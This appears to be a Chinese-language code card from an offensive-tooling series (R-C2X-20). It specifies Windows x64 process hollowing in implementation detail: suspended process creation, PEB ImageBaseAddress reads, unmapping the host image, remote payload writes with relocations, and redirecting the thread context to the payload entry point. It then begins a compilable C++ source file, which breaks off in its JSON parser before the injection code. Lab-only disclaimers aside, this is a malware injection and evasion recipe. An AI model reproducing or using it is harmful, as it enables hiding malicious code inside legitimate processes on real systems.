# Process Hollowing 映像替换（R-C2X-20）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64） ｜ 依赖与版本：Windows SDK 10.0.22621、MSVC 19.3x、`kernel32.lib`、`ntdll.dll`（运行时 `GetProcAddress` 解析） ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机；由本卡以 `CREATE_SUSPENDED` 自行创建 `<HOST_EXE>` 子进程，禁止对系统进程或第三方进程操作；`<HOST_EXE>` 与 `<PAYLOAD_PE>` 均为自备无害测试 PE 且同为 PE32+/AMD64 ｜ 动作：CreateProcessW(CREATE_SUSPENDED) → NtQueryInformationProcess(ProcessBasicInformation) → NtReadVirtualMemory(PEB+0x10 ImageBaseAddress) → NtUnmapViewOfSection → VirtualAllocEx(原基址, SizeOfImage) → WriteProcessMemory(PE 头与各节) → VirtualProtectEx 按节降权 → GetThreadContext/SetThreadContext(Rcx=入口点) → ResumeThread → 等待与退出码判读 ｜ 占位符：`<HOST_EXE>`、`<PAYLOAD_PE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-20 的完整可编译 C++17 单文件实现，源文件保存为 `ProcessHollowing.cpp`（UTF-8 无 BOM）。程序按经典 Process Hollowing 调用链在**自己创建的挂起子进程**中替换映像：以 `CREATE_SUSPENDED` 启动 `<HOST_EXE>` → `NtQueryInformationProcess(ProcessBasicInformation)` 取 `PebBaseAddress` → `NtReadVirtualMemory` 读 `PEB+0x10` 的 `ImageBaseAddress` → `NtUnmapViewOfSection` 解除宿主原映像映射 → 在原基址 `VirtualAllocEx` 申请 `SizeOfImage` 字节 → 按节写入 `<PAYLOAD_PE>` 的 PE 头与各节并按节设置保护 → 无外部导入校验、必要时按 `IMAGE_DIRECTORY_ENTRY_BASERELOC` 做重定位 → `GetThreadContext` 取上下文并写 `Rcx` 为入口地址 → `SetThreadContext` → `ResumeThread` → 等待子进程结束并读退出码。程序不接触任何既存进程，不打开 `<TARGET_PID>`，不对系统进程或第三方进程操作。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：4 个占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，`stderr` 输出 JSON Lines，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡只使用 D02 已登记的占位符：`<HOST_EXE>`（path，默认 `./host/demo-host.exe`）、`<PAYLOAD_PE>`（path，默认 `./payload/demo.exe`）、`<LOG_LEVEL>`（enum，默认 `INFO`）、`<CONFIG_FILE>`（默认 `./cskf.json`）。编译期默认值只是占位符：正式运行必须由命令行、环境变量或 JSON 显式提供 `<HOST_EXE>` 与 `<PAYLOAD_PE>`，且路径不得落在系统目录或 Program Files 下；只有宏默认值可用或命中系统目录护栏时退出 1（`E_ARG`）。

安全边界与输入条件：

- 子进程由本卡挂起创建，`<HOST_EXE>` 与 `<PAYLOAD_PE>` 都是操作者自备的无害测试文件（例如自行编译的空控制台 EXE 与只写日志退出的测试 EXE）；本卡不提供载荷 PE、不提交二进制或样例 PE，也不连接 C2、不下载文件、不绕过 EDR。禁止对系统进程、PPL/受保护进程、第三方软件或生产主机操作。
- 位数必须一致：源码要求本程序、`<HOST_EXE>` 与 `<PAYLOAD_PE>` 均为 PE32+ / `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），可选头 `Magic = 0x20B`。32 位宿主、WOW64 宿主或托管程序集都不在本卡范围，校验阶段退出 3（`E_VERIFY`）。
- x64 下重定位与 ASLR 的前提：宿主按 ASLR 随机基址加载，`<HOST_EXE>` 的 `ImageBaseAddress` 在运行前未知，只能从挂起子进程的 PEB 读取，不能硬编码。写入位置固定为宿主原基址；若 `<PAYLOAD_PE>` 的首选 `ImageBase` 与该基址不同（`delta = 宿主基址 - 载荷首选基址` 非 0），必须按 `IMAGE_DIRECTORY_ENTRY_BASERELOC` 逐项修正绝对地址，否则载荷内的全局指针与字符串地址会指向错误位置；若载荷已剥离重定位表或含不支持的重定位类型，退出 3（`E_VERIFY`）。同一基址写入（`delta = 0`）时无需重定位。
- 导入表约束：本卡**不解析导入表、不构造 IAT**，要求 `<PAYLOAD_PE>` 为无外部导入（导入目录与延迟导入目录均为空、无 CLR 头）的最小测试 PE，例如只用静态链接运行时或直接调用系统 DLL 的测试程序；若导入目录非空，退出 3（`E_VERIFY`），需扩展 `LoadLibraryA`/`GetProcAddress` 解析后才能加载。
- 异常清理：在 `ResumeThread` 成功之前任何一步失败，子进程都仍在挂起态，代码通过守卫调用 `TerminateProcess` 并等待其退出，再关闭进程与线程句柄，不留挂起进程；`ResumeThread` 之后等待超时或失败时，同样终止本卡创建的测试子进程并退出 2（`E_TIMEOUT` 或 `E_INTERNAL`）。

### 调用链关键约定与易错点

1. **`CREATE_SUSPENDED` 下的进程状态**：`CreateProcessW` 带 `CREATE_SUSPENDED` 返回时，进程对象、地址空间、PEB 与主线程已建立，主线程停在用户态启动流程 `ntdll!LdrpInitializeProcess` 之前，尚未解析导入表、尚未执行宿主入口点。必须先完成解映射、写入与上下文修改，再 `ResumeThread`。挂起计数为 1；`ResumeThread` 返回旧计数 1 才是预期，返回 0 表示线程未被挂起，返回 `(DWORD)-1` 表示失败。
2. **`PROCESS_BASIC_INFORMATION` 与 PEB 偏移**：`NtQueryInformationProcess(ProcessBasicInformation = 0)` 在 x64 上返回 0x30 字节结构：`ExitStatus`(+0x00, 4B)、`PebBaseAddress`(+0x08, 8B)、`AffinityMask`(+0x10, 8B)、`BasePriority`(+0x18, 4B)、`UniqueProcessId`(+0x20, 8B)、`InheritedFromUniqueProcessId`(+0x28, 8B)。缓冲区过小返回 `STATUS_INFO_LENGTH_MISMATCH`（`0xC0000004`）；`NTSTATUS` 为负表示失败，成功为 `STATUS_SUCCESS`（`0`）。x64 PEB 的 `ImageBaseAddress` 在 `PEB+0x10`（32 位是 `+0x08`），用 `NtReadVirtualMemory` 从子进程读 8 字节，不能读本进程 PEB，也不能把结构体当成本地 PEB 直接解引用；读取前句柄需 `PROCESS_QUERY_INFORMATION | PROCESS_VM_READ`（`0x410`）。
3. **`NtUnmapViewOfSection` 解除原映像**：以子进程句柄与 `Peb.ImageBaseAddress` 调用 `NtUnmapViewOfSection(hProcess, imageBase)`，等价于经典实现的 `ZwUnmapViewOfSection`。成功后该基址成为空闲区间；失败返回负 `NTSTATUS`，常见有 `STATUS_NOT_MAPPED_VIEW`（`0xC0000019`，目标区间不是已映射视图）与 `STATUS_ACCESS_DENIED`（`0xC0000022`）。本卡要求解映射成功才继续，不回退到“原地覆盖已映射节”：后者会触发写时复制与内存保护冲突。
4. **原基址分配与权限**：`VirtualAllocEx(hProcess, hostImageBase, SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)` 需要 `PROCESS_VM_OPERATION`（`0x8`）；若返回地址不等于 `hostImageBase`，说明原基址已被占用，本卡释放该分配并退出 2，不做跨基址改写（否则还需同步改写 `PEB.ImageBaseAddress`）。`SizeOfImage` 取自 `<PAYLOAD_PE>` 可选头 +0x38，须与 `SectionAlignment` 对齐、落在 0x1000–64 MiB 之间。随后 `WriteProcessMemory` 需要 `PROCESS_VM_WRITE | PROCESS_VM_OPERATION`（`0x28`），逐次核对 `lpNumberOfBytesWritten` 防止短写。
5. **写入 PE 头与各节的正确顺序**：先做本地 PE 校验与映像拼装（`std::vector<uint8_t>` 大小 `SizeOfImage`，零初始化），再按序写远程：① 文件偏移 0 起 `SizeOfHeaders` 字节写入 `hostImageBase + 0`，覆盖 DOS 头、`e_lfanew` 处的 `PE\0\0` 签名、COFF 头、可选头与节表；② 逐节写 `hostImageBase + VirtualAddress`，长度为 `align_up(max(VirtualSize, SizeOfRawData), SectionAlignment)`，数据来自本地映像缓冲（Raw 之后未初始化的 BSS 与对齐填充保持 0）；③ 用 `VirtualProtectEx` 把头部降为 `PAGE_READONLY`，各节按 `IMAGE_SCN_MEM_EXECUTE` / `IMAGE_SCN_MEM_READ` / `IMAGE_SCN_MEM_WRITE` 映射为 `PAGE_EXECUTE_READ`、`PAGE_EXECUTE_READWRITE`、`PAGE_READONLY`、`PAGE_NOACCESS` 等；④ `FlushInstructionCache`。不能把整块 `PAGE_READWRITE` 留在可执行节上：既触发 DEP，也形成异常大的可写可执行私有页。各节 `PointerToRawData + SizeOfRawData` 不得越出文件长度，`VirtualAddress + 对齐后大小` 不得越出 `SizeOfImage`。
6. **重定位表处理条件**：写入基址恒为 `hostImageBase`，载荷首选基址为 `OptionalHeader.ImageBase`（PE32+ 可选头 +0x18）。`delta = (int64_t)hostImageBase - (int64_t)payload.ImageBase` 为 0 时无需重定位；非 0 时遍历 `DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC]`（索引 5，可选头 +0x98）：每个 `IMAGE_BASE_RELOCATION` 块头为 `VirtualAddress`(+0, 4B) 与 `SizeOfBlock`(+4, 4B)，块头后每 2 字节一项，高 4 位是类型、低 12 位是页内偏移。`IMAGE_REL_BASED_ABSOLUTE`（0）跳过，`IMAGE_REL_BASED_DIR64`（10）把该 8 字节值加 `delta`，其余类型本卡拒绝。重定位在本地映像缓冲上完成，避免反复远程读写；块长度非法、越出 `SizeOfImage` 或重定位表缺失均退出 3（`E_VERIFY`）。
7. **入口点、上下文与恢复**：`AddressOfEntryPoint` 在 PE32+ 可选头 +0x10，入口地址 `EA = hostImageBase + AddressOfEntryPoint`。`GetThreadContext(hThread, &ctx)` 使用 `CONTEXT_FULL`，随后写 `ctx.Rcx = EA` 并 `SetThreadContext`，再 `ResumeThread`。这是 x64 经典 Process Hollowing 的写法：`Rcx` 承载用户态启动例程的入口参数，同时本卡写入位置就是宿主原基址、`PEB.ImageBaseAddress` 与之保持一致，加载器按可选头 `AddressOfEntryPoint` 计算的入口也等于 `EA`。不同 Windows 版本上挂起主线程的初始 `Rip` 与加载器重算入口时机存在差异，本卡未在靶场实测，需按「预期行为与失败分支」核对；若目标启用 CFG/CET/ACG 等缓解策略，私有可执行页可能被拦截，属未实测分支。
8. **等待与退出码判读**：`ResumeThread` 后 `WaitForSingleObject(hProcess, wait_ms)` 等待子进程终止；`WAIT_OBJECT_0` 再用 `GetExitCodeProcess` 读取退出码，0 记为成功，非 0 记为 2（`E_INTERNAL`）并附退出码。超时（`WAIT_TIMEOUT`）或 `WAIT_FAILED` 时，程序 `TerminateProcess` 本卡创建的测试子进程并等待回收，退出 2（`E_TIMEOUT` 或 `E_INTERNAL`），避免残留受篡改的测试进程。`STILL_ACTIVE`（259）只在未等待成功时用于歧义说明，不用作载荷成功判据。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<HOST_EXE>` | path，默认 `./host/demo-host.exe`；长度 ≤260 字符；不提交二进制 | `host_exe` | `CSKF_HOST_EXE` | `CSKF_HOST_EXE_DEFAULT` | `--host` | 由本卡挂起创建的自备无害宿主 PE，须为 AMD64 PE32+ 且不在系统目录 |
| `<PAYLOAD_PE>` | path，默认 `./payload/demo.exe`；≤64 MiB；不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload` | 写入宿主地址空间的自备无害测试 PE，须为 AMD64 PE32+ 且无外部导入 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有的程序选项（不是 D02 占位符）：`--wait-ms 100..600000`（默认 `5000`，只从命令行读取）、`--selftest`（只校验配置合并、PE 头解析与日志格式，不调用 `CreateProcessW` 及任何进程操作 API）、`--help`（打印用法退出 0）。正式运行时 `<HOST_EXE>` 与 `<PAYLOAD_PE>` 至少有一处来自命令行、环境变量或 JSON；只有编译期默认值可用时退出 1（`E_ARG`）。`--wait-ms abc` 归参数错误退出 1，`CSKF_*` 中 JSON 字段类型不符归 3（`E_VERIFY`）。

隔离靶场用的 `cskf.json` 示例（仅这三个字段）：

```json
{
  "host_exe": "./host/demo-host.exe",
  "payload_pe": "./payload/demo.exe",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`host_exe` 与 `payload_pe` 换成操作者自备无害测试 PE，均须为 AMD64 PE32+，且路径不得位于系统目录或 Program Files；该文件不含真实地址、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供（Windows 下 `main(int, char**)` 的命令行与环境变量按 ANSI 代码页传入）。
检测/噪声：读取配置文件本身不产生目标侧改动；配置内容不写入日志（`config.loaded` 只含规范化路径与日志级别），未知字段只记一次计数告警，不打印字段名与字段值。

注入示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：PowerShell `$env:CSKF_HOST_EXE='C:\CSKF\lab\demo-host.exe'; $env:CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe'; $env:CSKF_LOG_LEVEL='DEBUG'`，Bash `export CSKF_HOST_EXE='C:\CSKF\lab\demo-host.exe' CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe' CSKF_LOG_LEVEL=DEBUG`；编译宏示例 `cl ... /DCSKF_HOST_EXE_DEFAULT=\"C:\\CSKF\\lab\\demo-host.exe\" /DCSKF_PAYLOAD_PE_DEFAULT=\"C:\\CSKF\\lab\\demo.exe\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--payload p2.exe` 覆盖 `CSKF_PAYLOAD_PE=p1.exe`，后者覆盖 JSON 的 `payload_pe` 与宏默认值；`--selftest` 可在不创建子进程的前提下确认最终取值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `hollow`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`pe.host`、`pe.payload`、`api.resolved`、`create.suspended`、`pbi.ok`、`peb.read`、`unmap.ok`、`alloc.ok`、`image.ready`、`write.headers`、`write.section`、`protect.ok`、`flush.ok`、`context.ok`、`thread.resumed`、`process.exited`、`terminate.ok`。

一条虚构的成功流程日志示例（时间戳、路径、基址与字节数均为示意值，不是实测输出；实际日志中反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"hollow","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=C:\\CSKF\\lab\\demo-host.exe payload=C:\\CSKF\\lab\\demo.exe wait_ms=5000 log_level=INFO selftest=0"}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"hollow","event":"pe.payload","session_id":"","task_id":"","rc":0,"msg":"payload PE32+ AMD64 verified: size_of_image=0x10000 sections=4 entry_rva=0x1000 reloc_delta=0"}
{"ts":"2026-12-22T08:00:00.131Z","level":"INFO","component":"hollow","event":"create.suspended","session_id":"","task_id":"","rc":0,"msg":"host created suspended: pid=1234 tid=2345"}
{"ts":"2026-12-22T08:00:00.133Z","level":"INFO","component":"hollow","event":"peb.read","session_id":"","task_id":"","rc":0,"msg":"PEB ImageBaseAddress read: peb=0x80000 field=0x80010 image_base=0x140000000"}
{"ts":"2026-12-22T08:00:00.136Z","level":"INFO","component":"hollow","event":"unmap.ok","session_id":"","task_id":"","rc":0,"msg":"original image unmapped: base=0x140000000 ntstatus=0x0"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"hollow","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"remote image allocated at original base: base=0x140000000 size=0x10000 protect=PAGE_READWRITE"}
{"ts":"2026-12-22T08:00:00.145Z","level":"INFO","component":"hollow","event":"write.headers","session_id":"","task_id":"","rc":0,"msg":"PE headers written","bytes":1024}
{"ts":"2026-12-22T08:00:00.148Z","level":"INFO","component":"hollow","event":"thread.resumed","session_id":"","task_id":"","rc":0,"msg":"main thread resumed: entry=0x140001000 prev_suspend_count=1"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"hollow","event":"process.exited","session_id":"","task_id":"","rc":0,"msg":"child exited: exit_code=0"}
```
条件：日志中的路径与地址只用于说明字段含义，不记入正式卡文档或提交记录；`stderr` 重定向到文件时只保留在当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志只含路径、PE 元信息、基址、NTSTATUS、Win32 错误码、读写字节数与退出码，不写 PE 内容、哈希原文或任何凭据；按 D02 第 4.3 节脱敏。

下面给出完整、自包含、可直接用 MSVC x64 编译的单文件 C++17 源码（不依赖自定义头文件，不在源码中硬编码真实地址与占位符对应值）。

```cpp
// Process Hollowing 映像替换 — R-C2X-20；自备无害 AMD64 PE32+ 测试文件，仅挂起创建自有子进程。
// 依赖 Windows SDK 10.0.22621 / MSVC 19.3x / kernel32.lib；ntdll 导出运行时解析。
// 编译：cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHollowing.cpp kernel32.lib
#include <windows.h>
#include <winnt.h>
#include <algorithm>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwchar>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>

// 编译期默认值只是 D02 占位符；正式运行须由命令行 / CSKF_* 环境变量 / JSON 显式提供。
#ifndef CSKF_HOST_EXE_DEFAULT
#define CSKF_HOST_EXE_DEFAULT "./host/demo-host.exe"
#endif
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

namespace {
using NTSTATUS = LONG; // 32 位有符号；负数表示失败，0 为 STATUS_SUCCESS
constexpr NTSTATUS kOk = 0x00000000L;
constexpr NTSTATUS kInfoLenMismatch = static_cast<NTSTATUS>(0xC0000004L);
constexpr NTSTATUS kInvalidHandle = static_cast<NTSTATUS>(0xC0000008L);
constexpr NTSTATUS kInvalidParam = static_cast<NTSTATUS>(0xC000000DL);
constexpr NTSTATUS kNotMappedView = static_cast<NTSTATUS>(0xC0000019L);
constexpr NTSTATUS kAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
constexpr ULONG kProcessBasicInformation = 0; // PROCESSINFOCLASS 第 0 项
constexpr uint64_t kMaxFileBytes = 64ULL * 1024 * 1024; // D02 <PAYLOAD_PE> ≤64 MiB
constexpr size_t kMaxPathChars = 260, kMaxConfigBytes = 1024 * 1024;

// x64 PROCESS_BASIC_INFORMATION 布局（sizeof=0x30）：
// ExitStatus +0x00(4)、PebBaseAddress +0x08(8)、AffinityMask +0x10(8)、
// BasePriority +0x18(4)、UniqueProcessId +0x20(8)、InheritedFromUniqueProcessId +0x28(8)。
#pragma pack(push, 8)
struct MyPbi {
    NTSTATUS ExitStatus; PVOID PebBaseAddress; ULONG_PTR AffinityMask;
    LONG BasePriority; ULONG_PTR UniqueProcessId; ULONG_PTR InheritedFromUniqueProcessId;
};
#pragma pack(pop)
static_assert(sizeof(MyPbi) == 0x30, "x64 PBI layout");
// x64 PEB：+0x02 BeingDebugged、+0x08 Mutant、+0x10 ImageBaseAddress(8B)；32 位 PEB 在 +0x08。
constexpr SIZE_T kPebImageBaseOffsetX64 = 0x10;

// 运行时解析 ntdll 导出，避免链 ntdll.lib。
using FnQueryInfo = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using FnReadMem = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using FnUnmapView = NTSTATUS(NTAPI*)(HANDLE, PVOID);
struct NtApi { FnQueryInfo query = nullptr; FnReadMem read = nullptr; FnUnmapView unmap = nullptr; };

// ---------- 日志（D02 第 4 节：stderr 上的 JSON Lines） ----------
int g_log_level = 1; // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
int level_value(const char* lv) {
    if (!std::strcmp(lv, "DEBUG")) return 0;
    if (!std::strcmp(lv, "INFO")) return 1;
    if (!std::strcmp(lv, "WARN")) return 2;
    if (!std::strcmp(lv, "ERROR")) return 3;
    return -1;
}
std::string json_escape(const std::string& s) {
    std::string o; o.reserve(s.size() + 16);
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { o += '\\'; o += static_cast<char>(c); }
        else if (c == '\n') o += "\\n";
        else if (c == '\r') o += "\\r";
        else if (c == '\t') o += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
        else o += static_cast<char>(c);
    }
    return o;
}
std::string utc_now_ms() {
    auto now = std::chrono::system_clock::now();
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()) % 1000;
    std::time_t t = std::chrono::system_clock::to_time_t(now);
    std::tm utc{}; gmtime_s(&utc, &t); // MSVC CRT：UTC，不使用本地时区
    char b[64];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday, utc.tm_hour,
                  utc.tm_min, utc.tm_sec, static_cast<long long>(ms.count()));
    return b;
}
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1) {
    if (level_value(level) < g_log_level) return;
    std::string line = "{\"ts\":\"" + utc_now_ms() + "\",\"level\":\"" + level +
        "\",\"component\":\"hollow\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + json_escape(msg) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + json_escape(err) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}
std::string err_code(const char* code, const std::string& detail) {
    return std::string(code) + ": " + detail;
}
std::string hex64(uint64_t v) {
    char b[24]; std::snprintf(b, sizeof(b), "0x%llx", static_cast<unsigned long long>(v)); return b;
}
std::string win_err(DWORD e) { return "win32=" + std::to_string(e); }
std::string nt_err(NTSTATUS s) { return "ntstatus=" + hex64(static_cast<uint64_t>(s)); }
int nt_rc(NTSTATUS s) {
    return (s == kAccessDenied || s == kInvalidHandle) ? 4 : 2; // E_PERM : E_INTERNAL
}

// ---------- UTF-8 校验与转 UTF-16（Win32 宽字符路径需要） ----------
void append_utf8(std::string& o, unsigned int cp) {
    if (cp <= 0x7F) o.push_back(static_cast<char>(cp));
    else if (cp <= 0x7FF) { o += static_cast<char>(0xC0 | (cp >> 6)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
    else if (cp <= 0xFFFF) { o += static_cast<char>(0xE0 | (cp >> 12)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
    else { o += static_cast<char>(0xF0 | (cp >> 18)); o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F)); o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); o += static_cast<char>(0x80 | (cp & 0x3F)); }
}
bool utf8_to_wide(const std::string& in, std::wstring& out) {
    out.clear(); size_t i = 0;
    while (i < in.size()) {
        unsigned char c = static_cast<unsigned char>(in[i]); unsigned int cp = 0; size_t need = 0;
        if (c < 0x80) { cp = c; need = 1; }
        else if ((c & 0xE0) == 0xC0) { cp = c & 0x1Fu; need = 2; }
        else if ((c & 0xF0) == 0xE0) { cp = c & 0x0Fu; need = 3; }
        else if ((c & 0xF8) == 0xF0) { cp = c & 0x07u; need = 4; }
        else return false;
        if (i + need > in.size()) return false;
        for (size_t k = 1; k < need; ++k) {
            unsigned char cc = static_cast<unsigned char>(in[i + k]);
            if ((cc & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (cc & 0x3Fu);
        }
        if ((need == 2 && cp < 0x80) || (need == 3 && cp < 0x800) ||
            (need == 4 && cp < 0x10000) || cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        if (cp <= 0xFFFF) out.push_back(static_cast<wchar_t>(cp));
        else { cp -= 0x10000; out.push_back(static_cast<wchar_t>(0xD800 + (cp >> 10))); out.push_back(static_cast<wchar_t>(0xDC00 + (cp & 0x3FF))); }
        i += need;
    }
    return true;
}

// ---------- 最小严格 JSON 对象解析器（RFC 8259，仅标准库） ----------
struct JsonVal { bool str = false; std::string text; };
struct JsonDoc { std::map<std::string, JsonVal> f; bool dup = false, bad = false; std::string why; };
class JsonParser {
public:
    explicit JsonParser(const std::string& s) : s_(s) {}
    JsonDoc parse() {
        JsonDoc d; ws();
        if (!eat('{')) return fail(d, "top-level must be an object");
        ws(); if (eat('}')) return d;
        for (;;) {
            ws(); std::string k;
            if (!str(k)) return fail(d, "invalid object key");
            ws(); if (!eat(':')) return fail(d, "missing colon");
            ws(); JsonVal v;
            if (!val(v)) return fail(d, "invalid value");
            if (d.f.count(k)) d.dup = true; // 重复键按 E_JSON 拒绝
            d.f[k] = v; ws();
            if (eat('}')) break;
            if (!eat(',')) return fail(d, "expected comma or closing brace");
        }
        ws(); if (p_ != s_.size()) return fail(d, "trailing content");
        return d;
    }
private:
    static JsonDoc& fail(JsonDoc& d, const char* w) { d.bad = true; d.why = w; return d; }
    void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\r' || s_[p_] == '\n')) ++p_; }
    bool eat(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }
    bool hex4(unsigned int& v) {
        if (p_ + 4 > s_.size()) return false;
        v = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s_[p_++]; unsigned int d = 0;
            if (c >= '0' && c <= '9') d = static_cast<unsigned>(c - '0');
            else if (c >= 'a' && c <= 'f') d = static_cast<unsigned>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') d = static_cast<unsigned>(c - 'A' + 10);
            else return false;
            v = (v << 4) | d;
        }
        return true;
    }
    bool str(std::string& out) {
        if (!eat('"')) return false;
        out.clear();
        while (p_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) return false; // 未转义控制字符非法
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }
            if (p_ >= s_.size()) return false;
            char e = s_[p_++];
            switch (e) {
                case '"': case '\\': case '/': out.push_back(e); break;
                case 'b': out.push_back('\b'); break; case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break; case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        if (p_ + 2 > s_.size() || s_[p_] != '\\' || s_[p_ + 1] != 'u') return false;
                        p_ += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                    append_utf8(out, cp); break;
                }
                default: return false;
            }
        }
        return false;
    }
    bool nest(char o, char c) { // 跳过嵌套对象/数组（保持字符串感知）
        if (o != '{' && o != '[') return false;
        int level = 1;
        while (p_ < s_.size() && level > 0) {
            char ch = s_[p_++];
            if (ch == '"') { --p_; std::string dummy; if (!str(dummy)) return false; }
            else if (ch == o) { if (++level > 32) return false; }
            else if (ch == c) --level;
        }
        return level == 0;
    }
    bool val(JsonVal& v) {
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '"') { v.str = true; return str(v.text); }
        if (s_[p_] == '{') return nest('{', '}');
        if (s_[p_] == '[') return nest('[', ']');
        if (s_[p_] == '-' || (s_[p_] >= '0' && s_[p_] <= '9')) { // 数字词法
            if (s_[p_] == '-') ++p_;
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            if (p_ < s_.size() && s_[p_] == '.') {
                ++p_;
                if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            }
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {
                ++p_;
                if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
                if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            }
            return true;
        }
